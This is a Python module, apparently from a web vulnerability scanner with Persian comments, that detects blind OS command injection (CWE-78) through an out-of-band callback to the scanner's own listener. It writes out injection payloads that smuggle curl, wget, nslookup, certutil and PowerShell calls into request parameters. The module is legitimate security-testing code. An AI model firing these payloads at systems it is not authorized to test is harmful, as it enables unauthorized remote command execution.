"""
اثبات اجرای فرمان روی سرور (blind) با callback محلی — CWE-78. جانشین «reverse shell» برای اثبات.

هیچ شلی باز نمی‌شود. در پارامترهایی که به فرمان تبدیل می‌شوند، payloadهایی ارسال می‌شود که فقط
یک درخواست HTTP به listener اسکنر می‌فرستند (curl/wget/nslookup/ping در لینوکس، certutil/powershell در ویندوز).
اگر listener درخواست گرفت → فرمان اجرا شده است (RCE قطعی)، بدون اینکه بک‌دور یا اتصال تعاملی بسازیم.
"""

from __future__ import annotations

import logging
import time
from urllib.parse import urlsplit

from analyzers.base import (
    BaseAnalyzer,
    Confidence,
    EvidenceResult,
    FindingResult,
    ScanContext,
    ScanPhase,
    Severity,
)
from analyzers.ssrf import CallbackListener
from core.finding_factory import make_finding
from core.probe_utils import (
    active_allowed,
    body_of,
    describe_request,
    fetch_target,
    has_testable_input,
    iter_targets,
    profile_name,
)

logger = logging.getLogger("shadowscan.analyzers.cmd_blind")

MAX_TARGETS = 5
DELAY = 0.3


def payloads(url: str) -> tuple[str, ...]:
    host = url.split("//", 1)[1].split("/", 1)[0]
    return (
        f"; curl -s {url} #",
        f"; wget -q -O - {url} #",
        f"| nslookup {host.split(':')[0]} #",
        f"&& certutil -urlcache -split -f {url} x #",
        f"&& powershell -c \"Invoke-WebRequest '{url}'\" #",
        f"`curl -s {url}`",
    )


class BlindCommandInjectionAnalyzer(BaseAnalyzer):
    name = "cmd_blind"
    description = "اثبات Command Injection با callback محلی (بدون shell) — CWE-78"
    phase = ScanPhase.VULN_TESTING
    category = "command_injection"

    async def should_run(self, context: ScanContext) -> bool:
        return bool(self.enabled and has_testable_input(context))

    async def analyze(self, target_url, context, session) -> list[FindingResult]:
        if not active_allowed(session):
            logger.info("cmd_blind: پروفایل «%s» اجازه تست فعال ندارد؛ بررسی انجام نشد.", profile_name(session))
            return []
        listener = CallbackListener()
        try:
            await listener.start()
        except Exception:
            return []
        findings: list[FindingResult] = []
        seen: set[tuple[str, str]] = set()
        try:
            for target in iter_targets(context, max_urls=12)[:MAX_TARGETS]:
                _host = urlsplit(target["url"]).hostname or ""
                _cb_urls = (
                    [listener.local_url, listener.url]
                    if (_host in {"127.0.0.1", "localhost", "::1"} or "." not in _host)
                    else [listener.url, listener.local_url]
                )
                _all_payloads = [pl for _u in dict.fromkeys(_cb_urls) if _u for pl in payloads(_u)]
                for payload in _all_payloads:
                    before = len(listener.hits)
                    try:
                        await fetch_target(session, target, payload)
                    except Exception:
                        continue
                    time.sleep(DELAY)
                    if len(listener.hits) > before:
                        key = (target["url"], target["param"])
                        if key not in seen:
                            seen.add(key)
                            findings.append(make_finding(
                                title=f"Command Injection (اثبات با callback) در پارامتر «{target['param']}» ({target['method']})",
                                category="command_injection",
                                location=target["url"],
                                target=target_url,
                                description="پس از ارسال payload، listener اسکنر از سمت سرور هدف درخواست دریافت کرد؛ یعنی فرمان روی سرور اجرا شده است. payload فقط یک درخواست HTTP است و هیچ شل یا اتصال تعاملی ساخته نمی‌شود.",
                                cwe_id="CWE-78",
                                severity=Severity.CRITICAL,
                                confidence=Confidence.CERTAIN,
                                parameter=target["param"],
                                http_method=target["method"],
                                evidence_summary=f"callback دریافتی: {listener.hits[-1][:80]}",
                                poc_payload=payload,
                                evidence=[EvidenceResult(ev_type="request", title="درخواست تست", request_data=describe_request(target, payload), payload=payload),
                                          EvidenceResult(ev_type="raw", title="callback دریافتی در listener", raw_data="\n".join(listener.hits[-3:]), extra_data={"hits": len(listener.hits)})],
                            ))
                        break
        finally:
            await listener.stop()
        return findings


def _unused(*_):  # pragma: no cover
    return body_of(None)
